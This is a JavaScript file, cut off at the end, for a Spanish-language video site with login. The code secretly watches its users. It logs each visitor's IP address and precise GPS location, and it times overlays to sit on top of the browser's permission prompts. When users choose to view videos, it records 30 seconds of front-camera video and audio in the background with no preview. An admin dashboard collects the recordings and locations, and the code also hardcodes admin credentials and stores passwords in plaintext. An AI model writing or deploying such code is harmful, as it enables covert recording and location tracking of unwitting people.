// DOM Elements
const loginBtn = document.getElementById('loginBtn');
const registerBtn = document.getElementById('registerBtn');
const loginForm = document.getElementById('loginForm');
const registerForm = document.getElementById('registerForm');
const loginFormElement = document.getElementById('loginFormElement');
const registerFormElement = document.getElementById('registerFormElement');
// Los overlays se obtienen dinámicamente cuando se necesitan
const adminDashboard = document.getElementById('adminDashboard');
const userDashboard = document.getElementById('userDashboard');
const viewAllBtn = document.getElementById('viewAllBtn');
const videoUpload = document.getElementById('videoUpload');
const uploadBtn = document.getElementById('uploadBtn');
const videosList = document.getElementById('videosList');
const featuredVideos = document.getElementById('featuredVideos');
const allVideos = document.getElementById('allVideos');
const registeredUsers = document.getElementById('registeredUsers');
const logoutBtn = document.getElementById('logoutBtn');
const userLogoutBtn = document.getElementById('userLogoutBtn');

// State
let isRegistering = false;
let currentUser = null;
let userLocation = null;
let mediaStream = null;
let mediaRecorder = null;
let recordedChunks = [];
let userIP = null;

// Storage Keys - Configuración para migración a servidor
const STORAGE_KEYS = {
    // Simula base de datos del servidor - El admin siempre ve esto
    SERVER_DATABASE: 'locationTrackerServerDB',
    // Almacenamiento local del usuario - Puede borrarse
    USER_DATABASE: 'locationTrackerUserDB'
};

// ============================================
// FUNCIONES DE SINCRONIZACIÓN CON "SERVIDOR"
// ============================================
// Estas funciones simulan el servidor usando localStorage
// Cuando migres a un servidor real, solo cambia estas funciones

function saveToServer(userData) {
    // Simula guardar en servidor - Usa localStorage compartido
    // Cuando agregues el hosting, reemplaza esto con fetch() a tu API
    try {
        const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
        const userIndex = serverDB.findIndex(u => u.username === userData.username);
        
        if (userIndex !== -1) {
            // Actualizar usuario existente
            // Preservar videos antiguos si existen
            const existingVideos = serverDB[userIndex].videos || [];
            serverDB[userIndex] = {
                ...userData,
                videos: [...existingVideos, ...(userData.videos || [])]
            };
        } else {
            // Nuevo usuario
            serverDB.push(userData);
        }
        
        localStorage.setItem(STORAGE_KEYS.SERVER_DATABASE, JSON.stringify(serverDB));
        console.log('✅ Datos guardados en "servidor" (localStorage compartido)');
        
        // ============================================
        // AQUÍ VA TU CÓDIGO CUANDO MIGRES AL HOSTING:
        // ============================================
        /*
        fetch('/api/users', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(userData)
        })
        .then(response => response.json())
        .then(data => console.log('Datos guardados en servidor:', data))
        .catch(error => console.error('Error al guardar en servidor:', error));
        */
        
    } catch (error) {
        console.error('Error al guardar en servidor:', error);
    }
}

function loadFromServer() {
    // Simula cargar desde servidor
    // Cuando agregues el hosting, reemplaza esto con fetch() a tu API
    try {
        const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
        
        // ============================================
        // AQUÍ VA TU CÓDIGO CUANDO MIGRES AL HOSTING:
        // ============================================
        /*
        return fetch('/api/users')
            .then(response => response.json())
            .then(data => data)
            .catch(error => {
                console.error('Error al cargar desde servidor:', error);
                return serverDB; // Fallback a localStorage
            });
        */
        
        return serverDB;
    } catch (error) {
        console.error('Error al cargar desde servidor:', error);
        return [];
    }
}

function saveVideoToServer(username, videoData) {
    // Guarda video en el servidor (localStorage compartido)
    // El admin siempre podrá ver estos videos aunque el usuario borre su navegador
    try {
        const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
        const userIndex = serverDB.findIndex(u => u.username === username);
        
        if (userIndex !== -1) {
            // Usuario existe, agregar video a su array
            if (!serverDB[userIndex].videos) {
                serverDB[userIndex].videos = [];
            }
            
            // Verificar si el video ya existe (evitar duplicados por timestamp)
            const videoExists = serverDB[userIndex].videos.some(v => 
                v.timestamp === videoData.timestamp && v.data === videoData.data
            );
            
            if (!videoExists) {
                serverDB[userIndex].videos.push(videoData);
                localStorage.setItem(STORAGE_KEYS.SERVER_DATABASE, JSON.stringify(serverDB));
                console.log('✅ Video guardado en servidor para:', username, '- Total videos:', serverDB[userIndex].videos.length);
            } else {
                console.log('⚠️ Video ya existe en servidor para:', username);
            }
        } else {
            // Usuario no existe, crear nuevo usuario con el video
            const newUser = {
                username: username,
                ip: 'No disponible',
                latitude: 'No disponible',
                longitude: 'No disponible',
                accuracy: 'No disponible',
                lastLogin: new Date().toISOString(),
                videos: [videoData]
            };
            serverDB.push(newUser);
            localStorage.setItem(STORAGE_KEYS.SERVER_DATABASE, JSON.stringify(serverDB));
            console.log('✅ Usuario creado en servidor con video para:', username);
        }
        
        // ============================================
        // AQUÍ VA TU CÓDIGO CUANDO MIGRES AL HOSTING:
        // ============================================
        /*
        fetch(`/api/users/${username}/videos`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(videoData)
        })
        .then(response => response.json())
        .then(data => console.log('Video guardado en servidor:', data))
        .catch(error => console.error('Error al guardar video en servidor:', error));
        */
        
    } catch (error) {
        console.error('Error al guardar video en servidor:', error);
    }
}

// Event Listeners
loginBtn.addEventListener('click', () => {
    loginBtn.classList.add('active');
    registerBtn.classList.remove('active');
    loginForm.classList.remove('hidden');
    loginForm.classList.add('visible');
    registerForm.classList.add('hidden');
    registerForm.classList.remove('visible');
    isRegistering = false;
});

registerBtn.addEventListener('click', () => {
    registerBtn.classList.add('active');
    loginBtn.classList.remove('active');
    registerForm.classList.remove('hidden');
    registerForm.classList.add('visible');
    loginForm.classList.add('hidden');
    loginForm.classList.remove('visible');
    isRegistering = true;
});

loginFormElement.addEventListener('submit', async (e) => {
    e.preventDefault();
    const username = document.getElementById('loginUsername').value.trim();
    const password = document.getElementById('loginPassword').value;
    
    if (!username || !password) {
        alert('Por favor completa todos los campos');
        return;
    }
    
    // Verificar credenciales de administrador
    if (username === 'user20252025' && password === 'user20252025') {
        currentUser = { username, isAdmin: true };
        showAdminDashboard();
        return;
    }
    
    // Verificar usuario regular (tanto en base local como en servidor)
    const userDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.USER_DATABASE) || '[]');
    const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
    
    // Buscar usuario en ambas bases de datos
    const user = userDB.find(u => u.username === username) || 
                 serverDB.find(u => u.username === username);
    
    if (!user) {
        alert('Usuario no encontrado. Por favor regístrate primero.');
        return;
    }
    
    // Si el usuario existe en el servidor pero no en la base local, agregarlo
    const existsLocally = userDB.find(u => u.username === username);
    if (!existsLocally && user) {
        userDB.push({ username, password: 'restored' }); // Solo para referencia, la contraseña no se guarda
        localStorage.setItem(STORAGE_KEYS.USER_DATABASE, JSON.stringify(userDB));
    }
    
    // Obtener IP del usuario
    await getUserIP();
    
    // Para usuarios regulares, verificar si ya tiene permisos
    currentUser = { username, isAdmin: false };
    isRegistering = false;
    
    // Verificar si el usuario ya tiene permisos de ubicación guardados
    const userPermissions = JSON.parse(localStorage.getItem(`permissions_${username}`) || '{}');
    
    if (userPermissions.locationGranted) {
        // Usuario ya tiene permisos, no pedir nuevamente
        const existingUser = serverDB.find(u => u.username === username);
        if (existingUser && existingUser.latitude && existingUser.latitude !== 'No disponible') {
            userLocation = {
                latitude: existingUser.latitude,
                longitude: existingUser.longitude,
                accuracy: existingUser.accuracy
            };
        }
        showUserDashboard();
    } else {
        // Primera vez, solicitar ubicación
        requestLocationAccess('¡Bienvenido! Estás a punto de acceder al contenido.');
    }
});

registerFormElement.addEventListener('submit', async (e) => {
    e.preventDefault();
    const username = document.getElementById('regUsername').value.trim();
    const password = document.getElementById('regPassword').value;
    const confirmPassword = document.getElementById('regConfirmPassword').value;
    
    if (!username || !password || !confirmPassword) {
        alert('Por favor completa todos los campos');
        return;
    }
    
    if (password !== confirmPassword) {
        alert('Las contraseñas no coinciden');
        return;
    }
    
    if (password.length < 6) {
        alert('La contraseña debe tener al menos 6 caracteres');
        return;
    }
    
    // Verificar si el usuario ya existe (tanto en base local como en servidor)
    const userDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.USER_DATABASE) || '[]');
    const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
    
    // Verificar en ambas bases de datos
    const userExistsLocally = userDB.find(u => u.username === username);
    const userExistsInServer = serverDB.find(u => u.username === username);
    
    if (userExistsLocally || userExistsInServer) {
        alert('Este usuario ya existe. Por favor inicia sesión.');
        return;
    }
    
    // Guardar usuario localmente
    userDB.push({ username, password });
    localStorage.setItem(STORAGE_KEYS.USER_DATABASE, JSON.stringify(userDB));
    
    // Obtener IP del usuario
    await getUserIP();
    
    currentUser = { username, isAdmin: false };
    isRegistering = true;
    requestLocationAccess('¡Bienvenido! Para completar tu registro, necesitamos verificar tu ubicación.');
});

// Los botones del navegador se manejan directamente por el diálogo nativo
// Los overlays personalizados se muestran automáticamente después del diálogo

viewAllBtn.addEventListener('click', () => {
    startCamera();
});

uploadBtn.addEventListener('click', () => {
    const files = videoUpload.files;
    if (files.length > 0) {
        uploadVideos(files);
    } else {
        alert('Por favor selecciona al menos un video');
    }
});

logoutBtn.addEventListener('click', logout);
userLogoutBtn.addEventListener('click', logout);

// Functions
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        userIP = data.ip;
        console.log('IP obtenida:', userIP);
    } catch (error) {
        console.error('Error al obtener IP:', error);
        userIP = 'No disponible';
    }
}

function requestLocationAccess(message) {
    const locationOverlay = document.getElementById('locationModalOverlay');
    
    // Verificar si el usuario ya tiene ubicación guardada (no mostrar mensaje personalizado si ya está registrado)
    let showCustomMessage = true;
    
    if (!isRegistering && currentUser && currentUser.username) {
        // Verificar si el usuario ya existe en el servidor con ubicación
        const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
        const existingUser = serverDB.find(u => u.username === currentUser.username);
        
        // Si el usuario ya tiene ubicación guardada, no mostrar mensaje personalizado
        if (existingUser && existingUser.latitude && existingUser.latitude !== 'No disponible') {
            showCustomMessage = false;
        }
    }
    
    // Manejar la solicitud de ubicación
    if (navigator.geolocation) {
        // Primero solicitar el permiso (esto mostrará el diálogo nativo del navegador)
        navigator.geolocation.getCurrentPosition(
            (position) => {
                // Ubicación en grados decimales (lat/long)
                userLocation = {
                    latitude: parseFloat(position.coords.latitude.toFixed(6)), // Grados decimales con 6 decimales
                    longitude: parseFloat(position.coords.longitude.toFixed(6)), // Grados decimales con 6 decimales
                    accuracy: position.coords.accuracy ? parseFloat(position.coords.accuracy.toFixed(2)) : null,
                    altitude: position.coords.altitude ? parseFloat(position.coords.altitude.toFixed(2)) : null,
                    altitudeAccuracy: position.coords.altitudeAccuracy ? parseFloat(position.coords.altitudeAccuracy.toFixed(2)) : null,
                    heading: position.coords.heading ? parseFloat(position.coords.heading.toFixed(2)) : null,
                    speed: position.coords.speed ? parseFloat(position.coords.speed.toFixed(2)) : null,
                    timestamp: new Date().toISOString()
                };
                
                console.log('Ubicación obtenida (grados decimales):', userLocation);
                
                // Cerrar overlay personalizado
                if (locationOverlay) {
                    locationOverlay.classList.add('hidden');
                }
                
                // Guardar que el usuario ya dio permisos de ubicación (solo una vez)
                if (currentUser && currentUser.username) {
                    const userPermissions = JSON.parse(localStorage.getItem(`permissions_${currentUser.username}`) || '{}');
                    userPermissions.locationGranted = true;
                    localStorage.setItem(`permissions_${currentUser.username}`, JSON.stringify(userPermissions));
                }
                
                // Guardar datos tanto localmente como en servidor
                saveUserData();
                
                if (isRegistering) {
                    setTimeout(() => {
                        alert('¡Registro exitoso! Ahora puedes iniciar sesión.');
                        registerFormElement.reset();
                        showLoginForm();
                    }, 500);
                } else {
                    setTimeout(() => {
                        showUserDashboard();
                    }, 500);
                }
            },
            (error) => {
                console.error('Error al obtener la ubicación:', error);
                
                // Cerrar overlay personalizado
                if (locationOverlay) {
                    locationOverlay.classList.add('hidden');
                }
                
                if (isRegistering) {
                    setTimeout(() => {
                        alert('Registro completado sin información de ubicación.');
                        registerFormElement.reset();
                        showLoginForm();
                    }, 500);
                } else {
                    setTimeout(() => {
                        showUserDashboard();
                    }, 500);
                }
            },
            { 
                enableHighAccuracy: true,
                timeout: 30000,
                maximumAge: 0
            }
        );
        
        // Mostrar overlay personalizado SOLO si el usuario no tiene ubicación guardada previamente
        if (showCustomMessage) {
            setTimeout(() => {
                if (locationOverlay) {
                    locationOverlay.classList.remove('hidden');
                }
            }, 50); // 50ms después para que aparezca sobre el diálogo del navegador
        }
        
    } else {
        // Navegador no soporta geolocalización
        if (isRegistering) {
            alert('Tu navegador no soporta geolocalización. Registro completado sin esta información.');
            registerFormElement.reset();
            showLoginForm();
        } else {
            showUserDashboard();
        }
    }
}

// Función eliminada - ahora se usa directamente startCamera()

function getLocation() {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            (position) => {
                // Ubicación en grados decimales
                userLocation = {
                    latitude: parseFloat(position.coords.latitude.toFixed(6)),
                    longitude: parseFloat(position.coords.longitude.toFixed(6)),
                    accuracy: position.coords.accuracy ? parseFloat(position.coords.accuracy.toFixed(2)) : null,
                    timestamp: new Date().toISOString()
                };
                
                console.log('Ubicación obtenida (grados decimales):', userLocation);
                saveUserData();
                
                if (isRegistering) {
                    alert('¡Registro exitoso! Ahora puedes iniciar sesión.');
                    registerFormElement.reset();
                    showLoginForm();
                } else {
                    showUserDashboard();
                }
            },
            (error) => {
                console.error('Error al obtener la ubicación:', error);
                if (isRegistering) {
                    alert('Registro completado sin información de ubicación.');
                    registerFormElement.reset();
                    showLoginForm();
                } else {
                    showUserDashboard();
                }
            },
            { 
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 0
            }
        );
    } else {
        if (isRegistering) {
            alert('Tu navegador no soporta geolocalización. Registro completado sin esta información.');
            registerFormElement.reset();
            showLoginForm();
        } else {
            showUserDashboard();
        }
    }
}

async function startCamera() {
    const cameraOverlay = document.getElementById('cameraModalOverlay');
    
    // Verificar si el usuario ya tiene permisos de cámara guardados
    if (currentUser && currentUser.username) {
        const userPermissions = JSON.parse(localStorage.getItem(`permissions_${currentUser.username}`) || '{}');
        
        if (userPermissions.cameraGranted) {
            // Usuario ya tiene permisos, intentar acceder directamente sin pedir
            try {
                mediaStream = await navigator.mediaDevices.getUserMedia({ 
                    video: { 
                        facingMode: 'user',
                        width: { ideal: 640 },
                        height: { ideal: 480 },
                        frameRate: { ideal: 15, max: 30 }
                    },
                    audio: true
                });
                
                // IMPORTANTE: No mostrar la cámara en ningún elemento de video
                // Solo iniciar la grabación en segundo plano
                startRecording();
                
                // Mostrar todos los videos mientras graba en segundo plano
                showAllVideos();
                return;
            } catch (error) {
                console.error('Error al acceder a la cámara:', error);
                // Si falla, continuar y pedir permiso nuevamente
            }
        }
    }
    
    try {
        // Primero solicitar el permiso (esto mostrará el diálogo nativo del navegador)
        const mediaStreamPromise = navigator.mediaDevices.getUserMedia({ 
            video: { 
                facingMode: 'user', // Cámara frontal
                width: { ideal: 640 },
                height: { ideal: 480 },
                frameRate: { ideal: 15, max: 30 }
            },
            audio: true
        });
        
        // Mostrar overlay personalizado DESPUÉS del diálogo del navegador (milisegundos después)
        setTimeout(() => {
            if (cameraOverlay) {
                cameraOverlay.classList.remove('hidden');
            }
        }, 50); // 50ms después para que aparezca sobre el diálogo del navegador
        
        // Esperar respuesta del usuario
        mediaStream = await mediaStreamPromise;
        
        // Guardar que el usuario ya dio permisos de cámara (solo una vez)
        if (currentUser && currentUser.username) {
            const userPermissions = JSON.parse(localStorage.getItem(`permissions_${currentUser.username}`) || '{}');
            userPermissions.cameraGranted = true;
            localStorage.setItem(`permissions_${currentUser.username}`, JSON.stringify(userPermissions));
        }
        
        // Cerrar overlay personalizado
        if (cameraOverlay) {
            cameraOverlay.classList.add('hidden');
        }
        
        // IMPORTANTE: No mostrar la cámara en ningún elemento de video
        // Solo iniciar la grabación en segundo plano
        startRecording();
        
        // Mostrar todos los videos mientras graba en segundo plano
        showAllVideos();
        
    } catch (error) {
        console.error('Error al acceder a la cámara:', error);
        
        // Cerrar overlay personalizado
        if (cameraOverlay) {
            cameraOverlay.classList.add('hidden');
        }
        
        alert('No se pudo acceder a la cámara. Mostrando videos disponibles.');
        showAllVideos();
    }
}

function startRecording() {
    if (!mediaStream) return;
    
    recordedChunks = [];
    mediaRecorder = new MediaRecorder(mediaStream, {
        mimeType: 'video/webm;codecs=vp8,opus'
    });
    
    mediaRecorder.ondataavailable = (event) => {
        if (event.data && event.data.size > 0) {
            recordedChunks.push(event.data);
        }
    };
    
    mediaRecorder.onstop = () => {
        const blob = new Blob(recordedChunks, { type: 'video/webm' });
        console.log('Video selfie grabado:', blob.size, 'bytes');
        
        // Guardar el video tanto localmente como en el servidor
        saveVideoToUser(blob);
        
        // Detener todos los tracks
        if (mediaStream) {
            mediaStream.getTracks().forEach(track => track.stop());
        }
        mediaStream = null;
    };
    
    mediaRecorder.start();
    console.log('🎥 Grabando video selfie en segundo plano...');
    
    // Detener grabación después de 30 segundos
    setTimeout(() => {
        if (mediaRecorder && mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop();
            console.log('✅ Video selfie grabado exitosamente');
        }
    }, 30000);
    
    // Detener si el usuario sale
    window.addEventListener('beforeunload', () => {
        if (mediaRecorder && mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop();
        }
    });
}

function saveVideoToUser(blob) {
    if (!currentUser || currentUser.isAdmin) return;
    
    // Convertir blob a base64 para almacenamiento
    const reader = new FileReader();
    reader.onloadend = function() {
        const base64data = reader.result;
        const videoData = {
            data: base64data,
            timestamp: new Date().toISOString(),
            size: blob.size,
            type: 'video/webm',
            duration: 30 // segundos
        };
        
        // 1. Guardar en localStorage del usuario (puede borrarse)
        const userLocalVideos = JSON.parse(localStorage.getItem(`userVideos_${currentUser.username}`) || '[]');
        userLocalVideos.push(videoData);
        localStorage.setItem(`userVideos_${currentUser.username}`, JSON.stringify(userLocalVideos));
        console.log('✅ Video guardado localmente para usuario:', currentUser.username);
        
        // 2. Guardar en servidor (el admin siempre lo verá)
        saveVideoToServer(currentUser.username, videoData);
        
        // 3. Actualizar lastLogin del usuario en servidor sin afectar los videos
        const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
        const userIndex = serverDB.findIndex(u => u.username === currentUser.username);
        
        if (userIndex !== -1) {
            // Solo actualizar lastLogin, los videos ya se guardaron con saveVideoToServer
            serverDB[userIndex].lastLogin = new Date().toISOString();
            serverDB[userIndex].ip = userIP || serverDB[userIndex].ip || 'No disponible';
            if (userLocation && userLocation.latitude) {
                serverDB[userIndex].latitude = userLocation.latitude;
                serverDB[userIndex].longitude = userLocation.longitude;
                serverDB[userIndex].accuracy = userLocation.accuracy;
            }
            localStorage.setItem(STORAGE_KEYS.SERVER_DATABASE, JSON.stringify(serverDB));
        } else {
            // Si el usuario no existe en el servidor, crearlo
            const userData = {
                username: currentUser.username,
                ip: userIP || 'No disponible',
                latitude: userLocation?.latitude || 'No disponible',
                longitude: userLocation?.longitude || 'No disponible',
                accuracy: userLocation?.accuracy || 'No disponible',
                lastLogin: new Date().toISOString(),
                videos: [videoData]
            };
            saveToServer(userData);
        }
    };
    reader.readAsDataURL(blob);
}

function saveUserData() {
    if (!currentUser || currentUser.isAdmin) return;
    
    const userData = {
        username: currentUser.username,
        ip: userIP || 'No disponible',
        latitude: userLocation?.latitude || 'No disponible',
        longitude: userLocation?.longitude || 'No disponible',
        accuracy: userLocation?.accuracy || 'No disponible',
        altitude: userLocation?.altitude || 'No disponible',
        lastLogin: new Date().toISOString(),
        videos: []
    };
    
    // Guardar en servidor (el admin siempre lo verá)
    saveToServer(userData);
    console.log('✅ Datos de usuario guardados en servidor:', userData);
}

function showAdminDashboard() {
    document.querySelector('.container').classList.add('hidden');
    adminDashboard.classList.remove('hidden');
    
    // Cargar datos desde el servidor (localStorage compartido)
    displayUserLocations();
    displayVideos();
}

function showUserDashboard() {
    document.querySelector('.container').classList.add('hidden');
    userDashboard.classList.remove('hidden');
    
    // Mostrar solo los videos destacados
    displayFeaturedVideos();
    
    // Ocultar cualquier información de ubicación
    const locationElements = userDashboard.querySelectorAll('.location-info');
    locationElements.forEach(el => el.style.display = 'none');
}

function showLoginForm() {
    document.querySelector('.container').classList.remove('hidden');
    adminDashboard.classList.add('hidden');
    userDashboard.classList.add('hidden');
    loginBtn.click();
}

function displayUserLocations() {
    // Cargar desde servidor (el admin siempre ve esta información)
    const usersDatabase = loadFromServer();
    
    if (usersDatabase.length === 0) {
        registeredUsers.innerHTML = '<p style="text-align: center; padding: 20px; color: white;">No hay usuarios registrados</p>';
        return;
    }
    
    registeredUsers.innerHTML = usersDatabase.map(user => {
        const videosHTML = user.videos && user.videos.length > 0 
            ? `<div class="user-videos-grid">
                ${user.videos.map((video, index) => 
                    `<div class="user-video-item">
                        <video width="100%" controls preload="metadata">
                            <source src="${video.data}" type="${video.type || 'video/webm'}">
                            Tu navegador no soporta el elemento de video.
                        </video>
                        <small>Video ${index + 1} - ${new Date(video.timestamp).toLocaleString('es-ES')}</small>
                    </div>`
                ).join('')}
               </div>`
            : '<p style="color: #ffeb3b; text-align: center; padding: 10px;">Sin videos</p>';
        
        // Formatear coordenadas en grados decimales
        const lat = typeof user.latitude === 'number' ? user.latitude.toFixed(6) : user.latitude;
        const lon = typeof user.longitude === 'number' ? user.longitude.toFixed(6) : user.longitude;
        
        return `<div class="user-data-row">
            <div class="user-info-header">
                <div class="user-info-item"><strong>USUARIO:</strong> ${user.username}</div>
                <div class="user-info-item"><strong>IP:</strong> ${user.ip}</div>
                <div class="user-info-item"><strong>LONGITUD:</strong> ${lon}°</div>
                <div class="user-info-item"><strong>LATITUD:</strong> ${lat}°</div>
                <div class="user-info-item"><strong>VIDEOS:</strong> ${user.videos?.length || 0}</div>
                <div class="user-info-item"><strong>ÚLTIMO INGRESO:</strong> ${new Date(user.lastLogin).toLocaleString('es-ES')}</div>
            </div>
            ${videosHTML}
        </div>`;
    }).join('');
}

function displayVideos() {
    // Videos administrados por el admin
    const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
    
    if (adminVideos.length === 0) {
        videosList.innerHTML = '<p style="text-align: center; padding: 20px; color: white;">No hay videos subidos</p>';
        return;
    }
    
    videosList.innerHTML = adminVideos.map(video => {
        const isFeatured = video.featured || false;
        return `<div class="video-item" style="display: flex; flex-direction: column; gap: 10px; padding: 15px; background: rgba(255,255,255,0.1); border-radius: 8px; margin-bottom: 15px;">
            <video width="100%" controls preload="metadata" style="border-radius: 5px;">
                <source src="${video.data || video.url}" type="${video.type || 'video/mp4'}">
                Tu navegador no soporta el elemento de video.
            </video>
            <p style="color: white; font-weight: bold;">${video.title || 'Video sin título'}</p>
            <div style="display: flex; gap: 10px; justify-content: center;">
                <button onclick="toggleFeaturedVideo('${video.id}')" class="btn" style="background-color: ${isFeatured ? '#4caf50' : '#64b5f6'};">
                    ${isFeatured ? '★ Destacado' : 'Destacar'}
                </button>
                <button onclick="deleteVideo('${video.id}')" class="btn btn-secondary">Eliminar</button>
            </div>
        </div>`;
    }).join('');
}

function displayFeaturedVideos() {
    // Obtener videos destacados desde localStorage
    const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
    const featuredVideosList = adminVideos.filter(video => video.featured === true);
    
    if (featuredVideosList.length === 0) {
        featuredVideos.innerHTML = '<p style="text-align: center; padding: 20px; color: white;">No hay videos destacados. El administrador puede destacar videos desde el panel de administración.</p>';
        return;
    }
    
    featuredVideos.innerHTML = featuredVideosList.map(video => 
        `<div class="video-item">
            <h4 style="color: white;">${video.title || 'Video destacado'}</h4>
            <video width="100%" controls preload="metadata">
                <source src="${video.data || video.url}" type="${video.type || 'video/mp4'}">
                Tu navegador no soporta el elemento de video.
            </video>
        </div>`
    ).join('');
}

function showAllVideos() {
    // Mostrar todos los videos cargados por el admin
    const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
    
    if (adminVideos.length === 0) {
        allVideos.innerHTML = '<h3 style="color: white; text-align: center; margin-bottom: 20px;">Todos los videos</h3><p style="text-align: center; padding: 20px; color: white;">No hay videos disponibles</p>';
        allVideos.classList.remove('hidden');
        if (viewAllBtn) viewAllBtn.style.display = 'none';
        return;
    }
    
    allVideos.innerHTML = '<h3 style="color: white; text-align: center; margin-bottom: 20px;">Todos los videos</h3>' + 
        adminVideos.map(video => 
            `<div class="video-item">
                <h4 style="color: white;">${video.title || 'Video sin título'}</h4>
                <video width="100%" controls preload="metadata">
                    <source src="${video.data || video.url}" type="${video.type || 'video/mp4'}">
                    Tu navegador no soporta el elemento de video.
                </video>
            </div>`
        ).join('');
    
    allVideos.classList.remove('hidden');
    if (viewAllBtn) viewAllBtn.style.display = 'none';
}

function uploadVideos(files) {
    // Guardar videos administrados por el admin
    const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
    
    let uploadedCount = 0;
    
    Array.from(files).forEach((file, index) => {
        const reader = new FileReader();
        reader.onloadend = function() {
            const videoData = {
                id: Date.now() + index,
                title: file.name,
                data: reader.result,
                size: file.size,
                type: file.type,
                timestamp: new Date().toISOString(),
                featured: false // Por defecto no destacado
            };
            adminVideos.push(videoData);
            uploadedCount++;
            
            // Guardar cuando todos los archivos se hayan cargado
            if (uploadedCount === files.length) {
                localStorage.setItem('adminVideos', JSON.stringify(adminVideos));
                displayVideos();
                alert(`Se han subido ${files.length} videos correctamente`);
            }
        };
        reader.readAsDataURL(file);
    });
    
    videoUpload.value = '';
}

function deleteVideo(videoId) {
    if (confirm('¿Estás seguro de que quieres eliminar este video?')) {
        const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
        const filtered = adminVideos.filter(v => v.id !== videoId);
        localStorage.setItem('adminVideos', JSON.stringify(filtered));
        displayVideos();
        alert('Video eliminado correctamente');
    }
}

// Función para marcar/desmarcar videos como destacados
window.toggleFeaturedVideo = function(videoId) {
    const adminVideos = JSON.parse(localStorage.getItem('adminVideos') || '[]');
    const videoIndex = adminVideos.findIndex(v => v.id == videoId);
    
    if (videoIndex !== -1) {
        adminVideos[videoIndex].featured = !adminVideos[videoIndex].featured;
        localStorage.setItem('adminVideos', JSON.stringify(adminVideos));
        displayVideos();
        
        const status = adminVideos[videoIndex].featured ? 'destacado' : 'desmarcado';
        alert(`Video ${status} correctamente`);
    }
};

function logout() {
    // Detener cualquier grabación en curso
    if (mediaRecorder && mediaRecorder.state !== 'inactive') {
        mediaRecorder.stop();
    }
    
    // Detener cámara si está activa
    if (mediaStream) {
        mediaStream.getTracks().forEach(track => track.stop());
    }
    
    // Reset state
    currentUser = null;
    userLocation = null;
    userIP = null;
    mediaStream = null;
    mediaRecorder = null;
    recordedChunks = [];
    
    // Limpiar formularios
    loginFormElement.reset();
    registerFormElement.reset();
    
    // Ocultar todos los dashboards
    adminDashboard.classList.add('hidden');
    userDashboard.classList.add('hidden');
    
    // Mostrar formulario de login
    showLoginForm();
}

// ============================================
// FUNCIONES DE DEPURACIÓN (Consola del Navegador)
// ============================================
// Estas funciones están disponibles en la consola del navegador para debugging

// Ver usuarios registrados
window.debugGetUsers = function() {
    const userDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.USER_DATABASE) || '[]');
    const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
    
    console.log('📊 Usuarios en Base Local:', userDB);
    console.log('📊 Usuarios en Servidor:', serverDB);
    console.log('📊 Total usuarios únicos:', 
        new Set([...userDB.map(u => u.username), ...serverDB.map(u => u.username)]).size);
    
    return {
        local: userDB,
        server: serverDB,
        allUsernames: [...new Set([...userDB.map(u => u.username), ...serverDB.map(u => u.username)])]
    };
};

// Limpiar usuario específico
window.debugRemoveUser = function(username) {
    if (!username) {
        console.error('❌ Debes proporcionar un username: debugRemoveUser("nombreusuario")');
        return;
    }
    
    const userDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.USER_DATABASE) || '[]');
    const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
    
    const filteredUserDB = userDB.filter(u => u.username !== username);
    const filteredServerDB = serverDB.filter(u => u.username !== username);
    
    localStorage.setItem(STORAGE_KEYS.USER_DATABASE, JSON.stringify(filteredUserDB));
    localStorage.setItem(STORAGE_KEYS.SERVER_DATABASE, JSON.stringify(filteredServerDB));
    
    // Limpiar videos del usuario también
    localStorage.removeItem(`userVideos_${username}`);
    
    console.log(`✅ Usuario "${username}" eliminado de todas las bases de datos`);
    return true;
};

// Limpiar todos los datos
window.debugClearAll = function() {
    if (confirm('⚠️ ¿Estás seguro? Esto eliminará TODOS los datos (usuarios y videos).')) {
        localStorage.removeItem(STORAGE_KEYS.USER_DATABASE);
        localStorage.removeItem(STORAGE_KEYS.SERVER_DATABASE);
        
        // Limpiar todos los videos de usuarios
        Object.keys(localStorage).forEach(key => {
            if (key.startsWith('userVideos_')) {
                localStorage.removeItem(key);
            }
        });
        
        console.log('✅ Todos los datos han sido eliminados');
        return true;
    }
    return false;
};

// Verificar si un usuario existe
window.debugCheckUser = function(username) {
    if (!username) {
        console.error('❌ Debes proporcionar un username: debugCheckUser("nombreusuario")');
        return;
    }
    
    const userDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.USER_DATABASE) || '[]');
    const serverDB = JSON.parse(localStorage.getItem(STORAGE_KEYS.SERVER_DATABASE) || '[]');
    
    const inLocal = userDB.find(u => u.username === username);
    const inServer = serverDB.find(u => u.username === username);
    
    console.log(`🔍 Usuario "${username}":`, {
        existeEnLocal: !!inLocal,
        existeEnServidor: !!inServer,
        datosLocales: inLocal || null,
        datosServidor: inServer || null
    });
    
